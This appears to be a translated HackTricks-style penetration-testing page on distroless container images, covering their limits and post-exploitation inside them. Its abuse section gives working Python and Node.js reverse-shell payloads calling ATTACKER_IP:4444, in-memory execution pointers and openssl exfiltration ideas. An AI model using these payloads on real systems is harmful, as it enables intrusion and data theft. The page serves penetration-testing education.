# <span class="translation-source-anchor" id="distroless-containers"></span>Distroless 容器

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

**Distroless** 容器映像仅包含运行某个特定应用所需的**最少运行时组件**，并有意移除常见的发行版工具，例如软件包管理器、Shell 和大量通用用户空间实用工具。实际上，Distroless 映像通常只包含应用二进制文件或运行时、共享库、证书包，以及极简的文件系统布局。<sup>[[1]](#references)</sup>

重点不在于 Distroless 是一种新的内核隔离原语。Distroless 是一种**映像设计策略**。它改变的是容器文件系统**内部**可用的内容，而不是内核隔离容器的方式。这一区别很重要，因为 Distroless 主要通过减少攻击者在获得代码执行权限后可利用的内容来强化环境。它不能取代命名空间、seccomp、capabilities、AppArmor、SELinux 或其他任何运行时隔离机制。

## <span class="translation-source-anchor" id="why-distroless-exists"></span>为何采用 Distroless

使用 Distroless 映像主要是为了减少：

- 映像大小
- 映像的运维复杂性
- 可能包含漏洞的软件包和二进制文件数量
- 攻击者默认可用的漏洞利用后工具数量

这就是 Distroless 映像在生产环境应用部署中广受欢迎的原因。不包含 Shell、软件包管理器且几乎没有通用工具的容器，通常更容易进行运维管理；遭到入侵后，也更难被用于交互式滥用。

知名的 Distroless 风格映像系列包括：

- Google 的 Distroless 映像 <sup>[[1]](#references)</sup>
- Chainguard 的加固/极简映像 <sup>[[2]](#references)</sup>

检查确切的映像标签，以确认工作负载是否包含 Shell。[Google Distroless 调试映像](https://github.com/GoogleContainerTools/distroless#debug-images)（包括 `:debug` 和 `:debug-nonroot` 变体）包含 BusyBox Shell。请将这些变体留作故障排查之用；对于预期不带 Shell 运行的生产工作负载，请选择对应的非调试映像。

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Distroless 不代表什么

Distroless 容器**并不**意味着：

- 自动以无 root 权限运行
- 自动以非特权模式运行
- 自动设为只读
- 自动受到 seccomp、AppArmor 或 SELinux 的保护
- 自动免受容器逃逸攻击

仍然可以使用 `--privileged`、共享主机命名空间、危险的绑定挂载，或挂载的运行时套接字来运行 distroless 镜像。在这种情况下，镜像可能很精简，但容器仍可能极度不安全。Distroless 改变的是**用户空间攻击面**，而不是**内核信任边界**。

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>典型运行特征

当你攻陷一个 distroless 容器时，通常首先会发现，许多常见的假设都不再成立。容器中可能没有 `sh`、没有 `bash`、没有 `ls`、没有 `id`、没有 `cat`，有时甚至没有一个符合你惯常攻击手法预期的基于 libc 的环境。这会同时影响攻击和防御，因为缺少工具会让调试、事件响应和后渗透工作变得不同。

最常见的情况包括：

- 应用运行时存在，但除此之外几乎什么都没有
- 基于 shell 的载荷会因没有 shell 而失败
- 常见的枚举单行命令会因缺少辅助二进制文件而失败
- 通常还会启用文件系统保护，例如只读根文件系统，或在可写的 tmpfs 位置上设置 `noexec`

这种组合通常就是人们谈论“将 distroless 武器化”的原因。

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless 与后渗透

在 distroless 环境中，主要的攻击难点并不总是初始远程代码执行。问题往往出在后续环节。如果被利用的工作负载能在 Python、Node.js、Java 或 Go 等语言运行时中执行代码，你或许可以执行任意逻辑，但无法使用其他 Linux 目标中常见的、以 shell 为中心的常规工作流。

这意味着后渗透工作通常会转向以下三个方向之一：

1. **直接利用现有语言运行时**来枚举环境、打开套接字、读取文件或暂存额外载荷。
2. **将自己的工具载入内存**，以应对文件系统为只读或可写位置以 `noexec` 方式挂载的情况。
3. 如果应用或其依赖项中包含意外有用的内容，**滥用镜像中已有的二进制文件**。

## <span class="translation-source-anchor" id="abuse"></span>滥用

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>枚举已有的运行时

许多 distroless 容器中没有 shell，但仍有应用运行时。如果目标是 Python 服务，就有 Python；如果目标是 Node.js 服务，就有 Node。这通常足以提供枚举文件、读取环境变量、打开反向 shell，以及暂存内存中执行内容等功能，而且完全不必调用 `/bin/sh`。

Python 简单示例：

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Node.js 简单示例：

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- 恢复环境变量，其中通常包括凭据或服务端点
- 无需使用 `/bin/ls` 即可枚举文件系统
- 识别可写路径和挂载的机密信息

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>不使用 `/bin/sh` 的交互式运行时

如果映像中不包含 `sh` 或 `bash`，传统的基于 shell 的反向 shell 就会失败。在这种情况下，应在已安装的语言运行时中提供交互式会话，而不是启动一个并不存在的 shell。

例如，下面的 Python 载荷会通过套接字将交互式 Python 控制台重定向出去：

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

Node.js 中的等效做法可以通过套接字执行收到的 JavaScript。这是 JavaScript REPL，而不是操作系统 shell；文件系统、进程和网络操作必须通过 Node 的 API 执行：

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

这两个示例都需要出站连接和可用的解释器，而且只能提供该解释器所支持的功能。

如果映像中意外包含 `/bin/sh`，传统的解释器辅助型 shell 载荷仍然有用。这里将它们单独列出，因为它们并非真正不依赖 shell：

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

如果存在 `/bin/sh`，但使用交互式 PTY 不方便，那么较早的 Python 命令循环模式也很有用。这里保留了这种模式，并明确说明其实际依赖项：`subprocess.run(..., shell=True)` 会调用系统 shell，因此**不是**无 shell 技术。

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>完整示例：无 shell 的 Python 命令循环

如果映像中有 Python，但完全没有 shell，本地 Python REPL 仍可用于检查文件系统、环境和网络：

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

此循环不会调用 `/bin/sh`。它会直接执行 Python 表达式和语句，因此操作必须使用 Python API，而非 shell 命令。尽管存在这些限制，它仍能实现基本 shell 的许多功能：枚举文件系统和环境、访问数据、执行网络活动，以及通过已安装的运行时暂存更多载荷。

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>内存中执行工具

Distroless 映像通常还会搭配以下情况：

- `readOnlyRootFilesystem: true`
- 可写但带有 `noexec` 标记的 tmpfs，例如 `/dev/shm`
- 缺少软件包管理工具

这种组合会让经典的“将二进制文件下载到磁盘并运行”工作流变得不可靠。在这些情况下，内存执行技术就成了主要应对方案。

相关的专门页面是：

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

其中最相关的技术有：

- 通过脚本运行时使用 `memfd_create` + `execve` <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

对于 Python、Node.js 或 PHP 服务，入口点可能是应用程序漏洞，例如模板注入、原型污染或不安全的求值。如果该漏洞能在进程内实现代码执行，`/proc/self/mem` 技术可能无需 shell 或磁盘上的可执行文件就能运行加载器。这仍然是以容器进程的身份执行；要逃逸容器，还需要运行时或主机边界方面的独立弱点。前置条件请参见[只读/noexec/distroless 技术](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md)。

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>镜像中已有的二进制文件

一些 distroless 镜像仍包含运行所必需的二进制文件，在系统遭到入侵后可能派上用场。一个经常见到的例子是 `openssl`，因为应用有时需要它来执行加密或 TLS 相关任务。

快速搜索模式：

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

如果存在 `openssl`，它可能可用于：

- 建立出站 TLS 连接
- 通过获准的出站通道窃取数据
- 通过编码或加密的数据块暂存有效载荷数据

具体的滥用方式取决于实际安装了什么，但总体而言，distroless 并不意味着“完全没有工具”，而是意味着“工具远少于普通发行版镜像”。

## <span class="translation-source-anchor" id="checks"></span>检查

这些检查旨在确定镜像在实际运行中是否确实是 distroless，以及在后续利用阶段仍有哪些运行时或辅助二进制文件可用。

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

这里值得关注的是：

- 如果没有 shell，但存在 Python 或 Node 等运行时，后续利用应转向由运行时驱动的执行方式。
- 如果根文件系统为只读，且 `/dev/shm` 可写但带有 `noexec`，那么内存执行技术就更具实用性。
- 如果存在 `openssl`、`busybox` 或 `java` 等辅助二进制文件，它们可能提供足够的功能来逐步获取更多访问权限。

## <span class="translation-source-anchor" id="runtime-defaults"></span>运行时默认设置

| 镜像 / 平台类型 | 默认状态 | 典型行为 | 常见的手动弱化方式 |
| --- | --- | --- | --- |
| Google Distroless 风格镜像 | 有意打造的精简用户空间 | 没有 shell、没有包管理器，只有应用程序 / 运行时依赖项 | 添加调试层、sidecar shell，或复制 busybox 和工具进去 |
| Chainguard 精简镜像 | 有意打造的精简用户空间 | 减少软件包范围，通常专注于单一运行时或服务 | 使用 `:latest-dev` 或调试变体，在构建期间复制工具进去 |
| 使用 Distroless 镜像的 Kubernetes 工作负载 | 取决于 Pod 配置 | Distroless 只影响用户空间；Pod 的安全态势仍取决于 Pod 规范和运行时默认设置 | 添加临时调试容器、主机挂载或特权 Pod 设置 |
| 运行 Distroless 镜像的 Docker / Podman | 取决于运行标志 | 文件系统精简，但运行时安全性仍取决于标志和守护进程配置 | `--privileged`、共享主机命名空间、挂载运行时套接字、可写的主机绑定挂载 |

关键在于，Distroless 是一种**镜像属性**，而不是运行时保护。它的价值在于减少系统遭入侵后文件系统中可用的内容。多阶段构建是避免将构建工具放入最终镜像的常用方式。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>相关页面

适用于 distroless 环境中常见的文件系统和内存执行绕过：

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

适用于仍会影响 distroless 工作负载的容器运行时、套接字和挂载滥用：

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [GoogleContainerTools - Distroless 容器镜像](https://github.com/GoogleContainerTools/distroless)
- [2] [Chainguard Images 文档](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - Linux 手册页](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
